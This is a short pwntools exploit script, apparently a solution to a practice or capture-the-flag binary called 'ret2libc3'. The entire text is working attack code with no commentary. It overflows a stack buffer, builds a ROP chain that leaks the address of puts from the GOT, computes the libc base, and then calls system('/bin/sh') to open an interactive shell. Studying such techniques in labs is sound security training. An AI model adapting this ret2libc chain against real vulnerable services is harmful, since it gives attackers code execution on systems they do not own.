from pwn import *

context(os="linux", arch="amd64") 
p = process('./ret2libc3')
elf = ELF('./ret2libc3')
libc = elf.libc
#gdb.attach(p)

putsplt = 0x4010b0
putsgot = 0x404000
gadget = 0x40121e
ret = 0x40121f
mainaddr = 0x401273
payload = b'a' * 0x78 + p64(gadget) + p64(putsgot) + p64(putsplt) + p64(mainaddr)

p.sendline(payload)
p.recvuntil(b'Can you find it !?')

libcputs = u64(p.recv(6).ljust(8, b'\x00'))

print(hex(libcputs))
print(hex(libc.symbols['puts']))

libcbase = libcputs - libc.symbols['puts']
print(hex(libcbase))

binshaddr = next(libc.search(b'/bin/sh\x00')) + libcbase
sysaddr = libcbase + libc.symbols["system"]
print(hex(binshaddr))

payload = b'a' * 0x78 + p64(ret) + p64(gadget) + p64(binshaddr) + p64(sysaddr)

p.sendline(payload)

p.interactive()